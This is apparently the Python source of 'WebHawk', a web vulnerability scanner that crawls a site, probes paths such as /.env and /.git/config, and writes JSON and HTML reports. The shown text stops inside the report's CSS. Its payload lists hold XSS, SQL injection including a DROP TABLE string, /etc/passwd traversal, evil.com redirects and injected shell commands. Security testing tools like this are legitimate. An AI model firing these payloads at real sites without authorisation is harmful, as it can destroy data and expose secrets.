#!/usr/bin/env python3
"""
WebHawk - Advanced Web Security Scanner
A professional-grade CLI tool for discovering endpoints and testing web vulnerabilities
"""

import argparse
import requests
import json
import sys
from urllib.parse import urljoin, urlparse, parse_qs, urlencode, unquote
from datetime import datetime
from pathlib import Path
import re
from typing import List, Dict, Set, Tuple
from concurrent.futures import ThreadPoolExecutor, as_completed
import time
import random
import hashlib
from collections import defaultdict
import warnings
warnings.filterwarnings('ignore', message='Unverified HTTPS request')

class Colors:
    HEADER = '\033[95m'
    BLUE = '\033[94m'
    CYAN = '\033[96m'
    GREEN = '\033[92m'
    YELLOW = '\033[93m'
    RED = '\033[91m'
    END = '\033[0m'
    BOLD = '\033[1m'
    UNDERLINE = '\033[4m'

class WebHawk:
    
    ASCII_ARTS = [
        # Art 2 - Matrix Style
        f"""{Colors.GREEN}
     ╦ ╦┌─┐┌┐ ╦ ╦┌─┐┬ ┬┬┌─
     ║║║├┤ ├┴┐╠═╣├─┤││││├┴┐
     ╚╩╝└─┘└─┘╩ ╩┴ ┴└┴┘┴┴ ┴
    ╔══════════════════════════╗
    ║  Web Security Scanner    ║
    ║  [ INITIALIZING SCAN ]   ║
    ╚══════════════════════════╝
{Colors.END}""",
        # Art 3 - Hacker Style
        f"""{Colors.RED}
 ██╗    ██╗███████╗██████╗ ██╗  ██╗ █████╗ ██╗    ██╗██╗  ██╗
 ██║    ██║██╔════╝██╔══██╗██║  ██║██╔══██╗██║    ██║██║ ██╔╝
 ██║ █╗ ██║█████╗  ██████╔╝███████║███████║██║ █╗ ██║█████╔╝ 
 ██║███╗██║██╔══╝  ██╔══██╗██╔══██║██╔══██║██║███╗██║██╔═██╗ 
 ╚███╔███╔╝███████╗██████╔╝██║  ██║██║  ██║╚███╔███╔╝██║  ██╗
  ╚══╝╚══╝ ╚══════╝╚═════╝ ╚═╝  ╚═╝╚═╝  ╚═╝ ╚══╝╚══╝ ╚═╝  ╚═╝
                    [ Vulnerability Hunter ]
{Colors.END}""",
        # Art 4 - Compact Professional
        f"""{Colors.BLUE}
    ┌─────────────────────────────────────┐
    │  ╦ ╦╔═╗╔╗ ╦ ╦╔═╗╦ ╦╦╔═                │
    │  ║║║║╣ ╠╩╗╠═╣╠═╣║║║║╠╩╗               │
    │  ╚╩╝╚═╝╚═╝╩ ╩╩ ╩╚╩╝╩╩ ╩               │
    │─────────────────────────────────────│
    │  Advanced Security Testing Platform  │
    └─────────────────────────────────────┘
{Colors.END}""",
        # Art 5 - ASCII Hawk
        f"""{Colors.YELLOW}
        ___     
       ( ^ )    
      / o o \\   WebHawk Security Scanner
     (   >   )  ─────────────────────────
      \\ ─── /   Automated Vulnerability Detection
       /   \\    Endpoint Discovery & Analysis
      /     \\   
     /       \\  
{Colors.END}"""
    ]
    
    def __init__(self, domain: str, timeout: int = 10, threads: int = 10, aggressive: bool = False):
        self.domain = domain if domain.startswith('http') else f'https://{domain}'
        self.timeout = timeout
        self.threads = threads
        self.aggressive = aggressive
        self.visited_urls: Set[str] = set()
        self.discovered_endpoints: List[Dict] = []
        self.vulnerabilities: List[Dict] = []
        self.headers_issues: List[Dict] = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36'
        })
        
        # Advanced path discovery
        self.common_paths = [
            '/', '/admin', '/login', '/api', '/search', '/user', '/profile',
            '/contact', '/about', '/products', '/services', '/dashboard',
            '/api/v1', '/api/v2', '/wp-admin', '/phpmyadmin', '/administrator',
            '/backup', '/test', '/dev', '/staging', '/config', '/settings',
            '/upload', '/uploads', '/files', '/download', '/static', '/assets',
            '/.git/config', '/.env', '/robots.txt', '/sitemap.xml', '/.well-known',
            '/graphql', '/swagger', '/api-docs', '/debug', '/console'
        ]
        
        # Advanced XSS payloads
        self.xss_payloads = [
            '<script>alert(1)</script>',
            '"><script>alert(1)</script>',
            "javascript:alert(1)",
            '<img src=x onerror=alert(1)>',
            '"><img src=x onerror=alert(1)>',
            '<svg/onload=alert(1)>',
            '<iframe src="javascript:alert(1)">',
            '<body onload=alert(1)>',
            '"><svg/onload=alert(1)>',
            '<details open ontoggle=alert(1)>',
            '{{7*7}}',  # Template injection
            '${7*7}',   # Template injection
        ]
        
        # Advanced SQLi payloads
        self.sqli_payloads = [
            "'",
            '"',
            "1' OR '1'='1",
            "1' OR '1'='1'--",
            "' OR 1=1--",
            "' UNION SELECT NULL--",
            "' UNION SELECT NULL,NULL--",
            "admin'--",
            "' AND 1=1--",
            "' AND 1=2--",
            "1' ORDER BY 1--",
            "1' ORDER BY 10--",
            "' OR SLEEP(5)--",
            "1'; DROP TABLE users--"
        ]
        
        # Open redirect payloads
        self.redirect_payloads = [
            'https://evil.com',
            '//evil.com',
            '///evil.com',
            'https:evil.com',
            '\\\\evil.com',
            '//google.com',
            'javascript:alert(1)'
        ]
        
        # LFI/Path Traversal payloads
        self.lfi_payloads = [
            '../../../etc/passwd',
            '..\\..\\..\\windows\\win.ini',
            '....//....//....//etc/passwd',
            '..%2F..%2F..%2Fetc%2Fpasswd',
            '/etc/passwd',
            'file:///etc/passwd'
        ]
        
        # Command injection payloads
        self.cmd_payloads = [
            '; ls',
            '| ls',
            '`ls`',
            '$(ls)',
            '; whoami',
            '| whoami',
            '& whoami'
        ]

    def print_banner(self):
        """Print random ASCII art banner"""
        banner = random.choice(self.ASCII_ARTS)
        print(banner)
        print(f"{Colors.BLUE}{'═' * 50}{Colors.END}")
        print(f"{Colors.BOLD}Target:{Colors.END} {self.domain}")
        print(f"{Colors.BOLD}Threads:{Colors.END} {self.threads} | {Colors.BOLD}Timeout:{Colors.END} {self.timeout}s | {Colors.BOLD}Mode:{Colors.END} {'AGGRESSIVE' if self.aggressive else 'NORMAL'}")
        print(f"{Colors.BOLD}Scan ID:{Colors.END} {hashlib.md5(f'{self.domain}{datetime.now()}'.encode()).hexdigest()[:8]}")
        print(f"{Colors.BLUE}{'═' * 50}{Colors.END}\n")

    def check_security_headers(self, url: str):
        """Check for missing security headers"""
        try:
            resp = self.session.get(url, timeout=self.timeout, verify=False)
            headers = resp.headers
            
            security_headers = {
                'X-Frame-Options': 'Missing - Clickjacking possible',
                'X-Content-Type-Options': 'Missing - MIME sniffing possible',
                'Strict-Transport-Security': 'Missing - HTTPS not enforced',
                'Content-Security-Policy': 'Missing - XSS protection weak',
                'X-XSS-Protection': 'Missing - Browser XSS filter disabled',
                'Referrer-Policy': 'Missing - Information leakage possible'
            }
            
            for header, issue in security_headers.items():
                if header not in headers:
                    self.headers_issues.append({
                        'url': url,
                        'missing_header': header,
                        'impact': issue
                    })
        except Exception:
            pass

    def discover_endpoints(self) -> List[str]:
        """Advanced endpoint discovery"""
        print(f"{Colors.HEADER}[*] Phase 1: Endpoint Discovery{Colors.END}")
        endpoints = set()
        
        # Check common paths
        print(f"{Colors.CYAN}[*] Probing common paths...{Colors.END}")
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = {executor.submit(self.check_path, path): path for path in self.common_paths}
            
            for future in as_completed(futures):
                result = future.result()
                if result:
                    endpoints.add(result['url'])
                    self.discovered_endpoints.append(result)
                    status_color = Colors.GREEN if result['status'] < 400 else Colors.YELLOW
                    print(f"{status_color}[+] {result['url']} [{result['status']}] ({result['length']} bytes){Colors.END}")
        
        # Advanced crawling
        print(f"{Colors.CYAN}[*] Crawling web application...{Colors.END}")
        try:
            resp = self.session.get(self.domain, timeout=self.timeout, allow_redirects=True, verify=False)
            if resp.status_code == 200:
                # Extract all links
                links = set()
                links.update(re.findall(r'href=["\'](.*?)["\']', resp.text))
                links.update(re.findall(r'src=["\'](.*?)["\']', resp.text))
                links.update(re.findall(r'action=["\'](.*?)["\']', resp.text))
                
                # Extract API endpoints from JavaScript
                api_patterns = [
                    r'["\']([/]api[^"\']*)["\']',
                    r'["\']([/]v\d+[^"\']*)["\']',
                    r'fetch\(["\']([^"\']+)["\']',
                    r'axios\.[a-z]+\(["\']([^"\']+)["\']'
                ]
                
                for pattern in api_patterns:
                    links.update(re.findall(pattern, resp.text))
                
                for link in links:
                    if link and not link.startswith(('data:', 'mailto:', 'tel:', '#', 'javascript:')):
                        full_url = urljoin(self.domain, link)
                        parsed = urlparse(full_url)
                        
                        if parsed.netloc == urlparse(self.domain).netloc:
                            if full_url not in endpoints and len(endpoints) < 100:
                                endpoints.add(full_url)
                                print(f"{Colors.GREEN}[+] Discovered: {full_url}{Colors.END}")
        except Exception as e:
            print(f"{Colors.YELLOW}[!] Crawling error: {str(e)}{Colors.END}")
        
        # Check security headers
        print(f"{Colors.CYAN}[*] Analyzing security headers...{Colors.END}")
        self.check_security_headers(self.domain)
        
        return list(endpoints)

    def check_path(self, path: str) -> Dict:
        """Check if a path exists with advanced detection"""
        url = urljoin(self.domain, path)
        try:
            resp = self.session.get(url, timeout=self.timeout, allow_redirects=False, verify=False)
            if resp.status_code < 400 or resp.status_code == 401 or resp.status_code == 403:
                return {
                    'url': url,
                    'status': resp.status_code,
                    'length': len(resp.content),
                    'server': resp.headers.get('Server', 'Unknown')
                }
        except Exception:
            pass
        return None

    def test_xss(self, url: str):
        """Advanced XSS testing"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params:
            return
        
        for param in params:
            for payload in self.xss_payloads:
                test_params = params.copy()
                test_params[param] = [payload]
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params, doseq=True)}"
                
                try:
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    
                    # Check for reflection
                    if payload in resp.text and 'text/html' in resp.headers.get('Content-Type', ''):
                        # Check if payload is in dangerous context
                        dangerous_contexts = [
                            f'<script>{payload}',
                            f'>{payload}<',
                            f'"{payload}"',
                            f"'{payload}'",
                            payload  # Direct reflection
                        ]
                        
                        if any(ctx in resp.text for ctx in dangerous_contexts):
                            vuln = {
                                'type': 'XSS (Reflected)',
                                'severity': 'HIGH',
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'evidence': 'Payload reflected in dangerous context'
                            }
                            self.vulnerabilities.append(vuln)
                            print(f"{Colors.RED}[!] XSS FOUND: {url} (param: {param}){Colors.END}")
                            return
                    
                    # Check for template injection
                    if payload in ['{{7*7}}', '${7*7}']:
                        if '49' in resp.text:
                            vuln = {
                                'type': 'Template Injection',
                                'severity': 'CRITICAL',
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'evidence': 'Template expression evaluated (7*7=49)'
                            }
                            self.vulnerabilities.append(vuln)
                            print(f"{Colors.RED}[!] TEMPLATE INJECTION: {url} (param: {param}){Colors.END}")
                            return
                            
                except Exception:
                    pass

    def test_sqli(self, url: str):
        """Advanced SQL injection testing"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params:
            return
        
        # Get baseline response
        try:
            baseline = self.session.get(url, timeout=self.timeout, verify=False)
            baseline_time = baseline.elapsed.total_seconds()
            baseline_length = len(baseline.content)
        except Exception:
            return
        
        for param in params:
            error_found = False
            
            for payload in self.sqli_payloads:
                test_params = params.copy()
                test_params[param] = [payload]
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params, doseq=True)}"
                
                try:
                    start_time = time.time()
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    elapsed = time.time() - start_time
                    
                    # Check for SQL error messages
                    sql_errors = [
                        'sql syntax', 'mysql', 'sqlite', 'postgresql', 'ora-', 'mssql',
                        'syntax error', 'unterminated', 'database error', 'odbc',
                        'jdbc', 'db2', 'warning:', 'error in your sql', 'pg_query',
                        'mysqli', 'sqlstate', 'unexpected end of sql', 'quoted string',
                        'you have an error'
                    ]
                    
                    resp_lower = resp.text.lower()
                    for error in sql_errors:
                        if error in resp_lower and not error_found:
                            vuln = {
                                'type': 'SQL Injection (Error-based)',
                                'severity': 'CRITICAL',
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'evidence': f'SQL error message detected: {error}'
                            }
                            self.vulnerabilities.append(vuln)
                            print(f"{Colors.RED}[!] SQLi FOUND: {url} (param: {param}){Colors.END}")
                            error_found = True
                            return
                    
                    # Time-based detection
                    if 'SLEEP' in payload and elapsed > 4:
                        vuln = {
                            'type': 'SQL Injection (Time-based)',
                            'severity': 'CRITICAL',
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'evidence': f'Response delayed by {elapsed:.2f} seconds'
                        }
                        self.vulnerabilities.append(vuln)
                        print(f"{Colors.RED}[!] SQLi (Time-based) FOUND: {url} (param: {param}){Colors.END}")
                        return
                    
                    # Boolean-based detection
                    if "1=1" in payload or "1=2" in payload:
                        length_diff = abs(len(resp.content) - baseline_length)
                        if length_diff > 100:  # Significant difference
                            vuln = {
                                'type': 'SQL Injection (Boolean-based)',
                                'severity': 'CRITICAL',
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'evidence': f'Response length changed significantly ({length_diff} bytes)'
                            }
                            self.vulnerabilities.append(vuln)
                            print(f"{Colors.RED}[!] SQLi (Boolean-based) FOUND: {url} (param: {param}){Colors.END}")
                            return
                            
                except Exception:
                    pass

    def test_open_redirect(self, url: str):
        """Advanced open redirect testing"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        # Common redirect parameters
        redirect_params = ['redirect', 'url', 'next', 'return', 'returnTo', 'redir', 
                          'goto', 'link', 'target', 'dest', 'destination', 'continue',
                          'out', 'view', 'to', 'uri', 'path', 'reference']
        
        for param in params:
            if any(rp in param.lower() for rp in redirect_params):
                for payload in self.redirect_payloads:
                    test_params = params.copy()
                    test_params[param] = [payload]
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params, doseq=True)}"
                    
                    try:
                        resp = self.session.get(test_url, timeout=self.timeout, allow_redirects=False, verify=False)
                        
                        if 300 <= resp.status_code < 400:
                            location = resp.headers.get('Location', '')
                            if 'evil.com' in location or 'google.com' in location or location.startswith('//'):
                                vuln = {
                                    'type': 'Open Redirect',
                                    'severity': 'MEDIUM',
                                    'url': url,
                                    'parameter': param,
                                    'payload': payload,
                                    'evidence': f'Redirects to external domain: {location}'
                                }
                                self.vulnerabilities.append(vuln)
                                print(f"{Colors.YELLOW}[!] OPEN REDIRECT: {url} (param: {param}){Colors.END}")
                                return
                    except Exception:
                        pass

    def test_lfi(self, url: str):
        """Test for Local File Inclusion"""
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params:
            return
        
        # Common file parameters
        file_params = ['file', 'path', 'page', 'include', 'doc', 'document', 'folder', 'root']
        
        for param in params:
            if any(fp in param.lower() for fp in file_params) or self.aggressive:
                for payload in self.lfi_payloads:
                    test_params = params.copy()
                    test_params[param] = [payload]
                    test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params, doseq=True)}"
                    
                    try:
                        resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                        
                        # Check for file content indicators
                        lfi_indicators = [
                            'root:x:0:0:',  # /etc/passwd
                            '[extensions]',  # win.ini
                            'for 16-bit app support'
                        ]
                        
                        if any(indicator in resp.text for indicator in lfi_indicators):
                            vuln = {
                                'type': 'Local File Inclusion',
                                'severity': 'CRITICAL',
                                'url': url,
                                'parameter': param,
                                'payload': payload,
                                'evidence': 'System file content detected in response'
                            }
                            self.vulnerabilities.append(vuln)
                            print(f"{Colors.RED}[!] LFI FOUND: {url} (param: {param}){Colors.END}")
                            return
                    except Exception:
                        pass

    def test_command_injection(self, url: str):
        """Test for Command Injection"""
        if not self.aggressive:
            return
            
        parsed = urlparse(url)
        params = parse_qs(parsed.query)
        
        if not params:
            return
        
        for param in params:
            for payload in self.cmd_payloads:
                test_params = params.copy()
                test_params[param] = [payload]
                test_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}?{urlencode(test_params, doseq=True)}"
                
                try:
                    resp = self.session.get(test_url, timeout=self.timeout, verify=False)
                    
                    # Check for command output indicators
                    cmd_indicators = [
                        'bin', 'usr', 'root', 'home',  # ls output
                        'uid=', 'gid=',  # whoami output
                    ]
                    
                    if any(indicator in resp.text.lower() for indicator in cmd_indicators):
                        vuln = {
                            'type': 'Command Injection',
                            'severity': 'CRITICAL',
                            'url': url,
                            'parameter': param,
                            'payload': payload,
                            'evidence': 'Command execution output detected'
                        }
                        self.vulnerabilities.append(vuln)
                        print(f"{Colors.RED}[!] COMMAND INJECTION: {url} (param: {param}){Colors.END}")
                        return
                except Exception:
                    pass

    def run_security_tests(self, endpoints: List[str]):
        """Run comprehensive security tests"""
        print(f"\n{Colors.HEADER}[*] Phase 2: Vulnerability Scanning{Colors.END}")
        
        test_functions = [
            ('XSS', self.test_xss),
            ('SQLi', self.test_sqli),
            ('Open Redirect', self.test_open_redirect),
            ('LFI', self.test_lfi),
        ]
        
        if self.aggressive:
            test_functions.append(('Command Injection', self.test_command_injection))
        
        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            for name, test_func in test_functions:
                print(f"{Colors.CYAN}[*] Testing for {name}...{Colors.END}")
                futures = [executor.submit(test_func, endpoint) for endpoint in endpoints]
                for future in as_completed(futures):
                    try:
                        future.result()
                    except Exception:
                        pass
                time.sleep(0.2)

    def get_unique_filename(self, directory: str, base_name: str, extension: str) -> str:
        """Generate unique filename with auto-incrementing index if file exists"""
        file_path = f"{directory}/{base_name}.{extension}"
        
        # If file doesn't exist, return the original name
        if not Path(file_path).exists():
            return file_path
        
        # If file exists, add incrementing index
        index = 1
        while True:
            file_path = f"{directory}/{base_name}({index}).{extension}"
            if not Path(file_path).exists():
                return file_path
            index += 1

    def generate_json_report(self, output_file: str):
        """Generate detailed JSON report"""
        report = {
            'scan_metadata': {
                'target': self.domain,
                'timestamp': datetime.now().isoformat(),
                'scan_duration': '00:00:00',  # Can be calculated
                'scanner_version': 'WebHawk v2.0',
                'mode': 'AGGRESSIVE' if self.aggressive else 'NORMAL'
            },
            'statistics': {
                'total_endpoints': len(self.discovered_endpoints),
                'total_vulnerabilities': len(self.vulnerabilities),
                'critical': len([v for v in self.vulnerabilities if v['severity'] == 'CRITICAL']),
                'high': len([v for v in self.vulnerabilities if v['severity'] == 'HIGH']),
                'medium': len([v for v in self.vulnerabilities if v['severity'] == 'MEDIUM']),
                'security_headers_missing': len(self.headers_issues)
            },
            'endpoints': self.discovered_endpoints,
            'vulnerabilities': self.vulnerabilities,
            'security_headers': self.headers_issues
        }
        
        with open(output_file, 'w') as f:
            json.dump(report, f, indent=2)
        
        print(f"\n{Colors.GREEN}[✓] JSON report: {output_file}{Colors.END}")

    def generate_html_report(self, output_file: str):
        """Generate professional HTML report with elegant design"""
        
        vuln_by_severity = defaultdict(list)
        for vuln in self.vulnerabilities:
            vuln_by_severity[vuln['severity']].append(vuln)
        
        html = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>WebHawk Security Assessment - {urlparse(self.domain).netloc}</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Inter:wght@300;400;500;600;700&family=JetBrains+Mono:wght@400;500&display=swap');
        
        * {{ 
            margin: 0; 
            padding: 0; 
            box-sizing: border-box; 
        }}
        
        :root {{
            --primary: #2563eb;
            --critical: #dc2626;
            --high: #ea580c;
            --medium: #f59e0b;
            --low: #16a34a;
            --success: #10b981;
            --bg-primary: #ffffff;
            --bg-secondary: #f8fafc;
            --text-primary: #0f172a;
            --text-secondary: #64748b;
            --border: #e2e8f0;
        }}
        
        body {{ 
            font-family: 'Inter', -apple-system, BlinkMacSystemFont, sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: var(--text-primary);
            line-height: 1.6;
            padding: 30px 20px;
            min-height: 100vh;
        }}
        
        .container {{ 
            max-width: 1200px;
            margin: 0 auto;
            background: var(--bg-primary);
            box-shadow: 0 20px 50px rgba(0,0,0,0.2);
            border-radius: 12px;
            overflow: hidden;
            animation: slideIn 0.5s ease-out;
        }}
        
        @keyframes slideIn {{
            from {{ opacity: 0; transform: translateY(20px); }}
            to {{ opacity: 1; transform: translateY(0); }}
        }}
        
        /* Header Section */
        .header {{
            background: linear-gradient(135deg, #1e293b 0%, #334155 100%);
            color: white;
            padding: 48px 60px;
            position: relative;
            overflow: hidden;
        }}
        
        .header::before {{
            content: '';
            position: absolute;
            top: -50%;
            right: -50%;
            width: 200%;
            height: 200%;
            background: radial-gradient(circle, rgba(255,255,255,0.1) 0%, transparent 70%);
            animation: pulse 4s ease-in-out infinite;
        }}
        
        @keyframes pulse {{
            0%, 100% {{ transform: scale(1); opacity: 0.5; }}
            50% {{ transform: scale(1.1); opacity: 0.3; }}
        }}
        
        .header-content {{
            position: relative;
            z-index: 1;
        }}
        
        .header-top {{
            display: flex;
            justify-content: space-between;
            align-items: flex-start;
            margin-bottom: 32px;
        }}
        
        .logo {{
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
            font-weight: 500;
            letter-spacing: 2px;
            background: linear-gradient(90deg, #60a5fa, #a78bfa);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
            animation: glow 2s ease-in-out infinite alternate;
        }}
        
        @keyframes glow {{
            from {{ opacity: 0.8; }}
            to {{ opacity: 1; }}
        }}
        
        .scan-id {{
            font-family: 'JetBrains Mono', monospace;
            font-size: 12px;
            background: rgba(255,255,255,0.1);
            padding: 8px 16px;
            border-radius: 6px;
            border: 1px solid rgba(255,255,255,0.2);
            backdrop-filter: blur(10px);
        }}
        
        h1 {{
            font-size: 36px;
            font-weight: 700;
            margin-bottom: 16px;
            letter-spacing: -0.5px;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.2);
        }}
        
        .target-info {{
            font-size: 20px;
            font-weight: 500;
            margin-bottom: 12px;
            background: linear-gradient(90deg, #ffffff, #94a3b8);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }}
        
        .meta-info {{
            font-size: 13px;
            opacity: 0.7;
            font-family: 'JetBrains Mono', monospace;
        }}
        
        /* Executive Summary */
        .executive-summary {{
            padding: 48px 60px;
            background: linear-gradient(135deg, #f8fafc 0%, #e2e8f0 100%);
            border-bottom: 1px solid var(--border);
        }}
        
        .summary-title {{
            font-size: 14px;
            font-weight: 700;
            color: var(--text-secondary);
            margin-bottom: 24px;
            text-transform: uppercase;
            letter-spacing: 1.5px;
        }}
        
        .metrics-grid {{
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(180px, 1fr));
            gap: 20px;
        }}
        
        .metric {{
            background: var(--bg-primary);
            padding: 28px;
            border-radius: 12px;
            border: 1px solid var(--border);
            transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
            position: relative;
            overflow: hidden;
        }}
        
        .metric::before {{
            content: '';
            position: absolute;
            top: 0;
            left: 0;
            width: 100%;
            height: 4px;
            background: linear-gradient(90deg, var(--metric-color), transparent);
            opacity: 0;
            transition: opacity 0.3s ease;
        }}
        
        .metric:hover {{
            transform: translateY(-8px);
            box-shadow: 0 12px 24px rgba(0,0,0,0.15);
        }}
        
        .metric:hover::before {{
            opacity: 1;
        }}
        
        .metric.critical {{ --metric-color: var(--critical); }}
        .metric.high {{ --metric-color: var(--high); }}
        .metric.medium {{ --metric-color: var(--medium); }}
        .metric.info {{ --metric-color: var(--primary); }}
        .metric.success {{ --metric-color: var(--success); }}
        
        .metric-value {{
            font-size: 42px;
            font-weight: 800;
            margin-bottom: 8px;
            line-height: 1;
            background: linear-gradient(135deg, var(--metric-color), var(--metric-color));
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }}
        
        .metric-label {{
            font-size: 12px;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: var(--text-secondary);
            font-weight: 600;
        }}
        
        /* Section Styling */
        .section {{
            padding: 48px 60px;
            border-bottom: 1px solid var(--border);
            animation: fadeIn 0.6s ease-out;
        }}
        
        @keyframes fadeIn {{
            from {{ opacity: 0; }}
            to {{ opacity: 1; }}
        }}
        
        .section-header {{
            margin-bottom: 32px;
            padding-bottom: 16px;
            border-bottom: 2px solid var(--text-primary);
            position: relative;
        }}
        
        .section-header::after {{
            content: '';
            position: absolute;
            bottom: -2px;
            left: 0;
            width: 80px;
            height: 2px;
            background: linear-gradient(90deg, var(--primary), transparent);
        }}
        
        .section-title {{
            font-size: 28px;
            font-weight: 700;
            color: var(--text-primary);
            margin-bottom: 8px;
        }}
        
        .section-subtitle {{
            font-size: 14px;
            color: var(--text-secondary);
        }}
        
        /* Table Styling */
        table {{
            width: 100%;
            border-collapse: separate;
            border-spacing: 0;
            margin: 24px 0;
            border: 1px solid var(--border);
            border-radius: 8px;
            overflow: hidden;
        }}
        
        thead {{
            background: linear-gradient(135deg, #f1f5f9, #e2e8f0);
        }}
        
        th {{
            padding: 16px;
            text-align: left;
            font-weight: 600;
            font-size: 12px;
            text-transform: uppercase;
            letter-spacing: 0.5px;
            color: var(--text-primary);
            border-bottom: 2px solid var(--border);
        }}
        
        td {{
            padding: 16px;
            border-bottom: 1px solid #f0f0f0;
            font-size: 14px;
        }}
        
        tbody tr {{
            transition: background-color 0.2s ease;
        }}
        
        tbody tr:hover {{
            background: var(--bg-secondary);
        }}
        
        tbody tr:last-child td {{
            border-bottom: none;
        }}
        
        /* Vulnerability Cards */
        .severity-group {{
            margin: 40px 0;
        }}
        
        .severity-header {{
            display: flex;
            align-items: center;
            margin-bottom: 24px;
            padding: 16px 20px;
            background: var(--bg-secondary);
            border-radius: 8px;
            border-left: 4px solid var(--severity-color);
        }}
        
        .severity-indicator {{
            width: 16px;
            height: 16px;
            border-radius: 50%;
            margin-right: 12px;
            background: var(--severity-color);
            box-shadow: 0 0 12px var(--severity-color);
            animation: blink 2s ease-in-out infinite;
        }}
        
        @keyframes blink {{
            0%, 100% {{ opacity: 1; }}
            50% {{ opacity: 0.5; }}
        }}
        
        .severity-title {{
            font-size: 18px;
            font-weight: 700;
            color: var(--text-primary);
        }}
        
        .severity-count {{
            margin-left: auto;
            font-size: 14px;
            color: var(--text-secondary);
            font-weight: 600;
            background: white;
            padding: 4px 12px;
            border-radius: 20px;
        }}
        
        .vuln-card {{
            background: var(--bg-primary);
            border: 1px solid var(--border);
            border-left: 4px solid var(--severity-color);
            margin-bottom: 20px;
            border-radius: 8px;
            overflow: hidden;
            transition: all 0.3s ease;
        }}
        
        .vuln-card:hover {{
            box-shadow: 0 8px 24px rgba(0,0,0,0.12);
            transform: translateX(4px);
        }}
        
        .vuln-card.CRITICAL {{ --severity-color: var(--critical); }}
        .vuln-card.HIGH {{ --severity-color: var(--high); }}
        .vuln-card.MEDIUM {{ --severity-color: var(--medium); }}
        .vuln-card.LOW {{ --severity-color: var(--low); }}
        
        .vuln-header {{
            padding: 24px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            background: linear-gradient(135deg, var(--bg-secondary), var(--bg-primary));
            border-bottom: 1px solid var(--border);
        }}
        
        .vuln-type {{
            font-size: 18px;
            font-weight: 600;
            color: var(--text-primary);
        }}
        
        .severity-badge {{
            padding: 6px 14px;
            border-radius: 20px;
            font-size: 11px;
            font-weight: 700;
            letter-spacing: 0.5px;
            text-transform: uppercase;
            background: var(--severity-color);
            color: white;
            box-shadow: 0 2px 8px rgba(0,0,0,0.15);
        }}
        
        .vuln-body {{
            padding: 24px;
        }}
        
        .vuln-detail {{
            margin-bottom: 20px;
            padding: 16px;
            background: var(--bg-secondary);
            border-radius: 6px;
            border-left: 3px solid var(--border);
        }}
        
        .vuln-detail:last-child {{
            margin-bottom: 0;
        }}
        
        .detail-label {{
            font-size: 11px;
            text-transform: uppercase;
            letter-spacing: 1px;
            color: var(--text-secondary);
            font-weight: 700;
            margin-bottom: 8px;
        }}
        
        .detail-content {{
            font-size: 14px;
            color: var(--text-primary);
            line-height: 1.6;
        }}
        
        code {{
            background: #1e293b;
            color: #e2e8f0;
            padding: 4px 10px;
            border-radius: 4px;
            font-family: 'JetBrains Mono', monospace;
            font-size: 13px;
            border: 1px solid #334155;
            word-break: break-all;
            display: inline-block;
            margin: 2px 0;
        }}
        
        .code-block {{
            background: #1e293b;
            color: #e2e8f0;
            padding: 20px;
            border-radius: 8px;
            font-family: 'JetBrains Mono', monospace;
            font-size: 13px;
            overflow-x: auto;
            margin: 12px 0;
            border: 1px solid #334155;
            box-shadow: inset 0 2px 8px rgba(0,0,0,0.3);
        }}
        
        /* Status Messages */
        .status-success {{
            padding: 48px;
            text-align: center;
            background: linear-gradient(135deg, #d1fae5, #a7f3d0);
            border: 2px solid var(--success);
            border-radius: 12px;
            color: #065f46;
            animation: successPulse 2s ease-in-out infinite;
        }}
        
        @keyframes successPulse {{
            0%, 100% {{ transform: scale(1); }}
            50% {{ transform: scale(1.02); }}
        }}
        
        .status-success::before {{
            content: "✓";
            display: block;
            font-size: 64px;
            margin-bottom: 20px;
            color: var(--success);
            animation: checkmark 0.6s ease-out;
        }}
        
        @keyframes checkmark {{
            from {{ transform: scale(0) rotate(-45deg); opacity: 0; }}
            to {{ transform: scale(1) rotate(0deg); opacity: 1; }}
        }}
        
        /* Footer */
        .footer {{
            background: linear-gradient(135deg, #1e293b, #0f172a);
            color: white;
            padding: 40px 60px;
            font-size: 13px;
        }}
        
        .footer-content {{
            display: flex;
            justify-content: space-between;
            align-items: center;
        }}
        
        .footer-brand {{
            font-family: 'JetBrains Mono', monospace;
            font-weight: 600;
            font-size: 16px;
            background: linear-gradient(90deg, #60a5fa, #a78bfa);
            -webkit-background-clip: text;
            -webkit-text-fill-color: transparent;
        }}
        
        .footer-meta {{
            opacity: 0.7;
            font-family: 'JetBrains Mono', monospace;
        }}
        
        /* Print Styles */
        @media print {{
            body {{ 
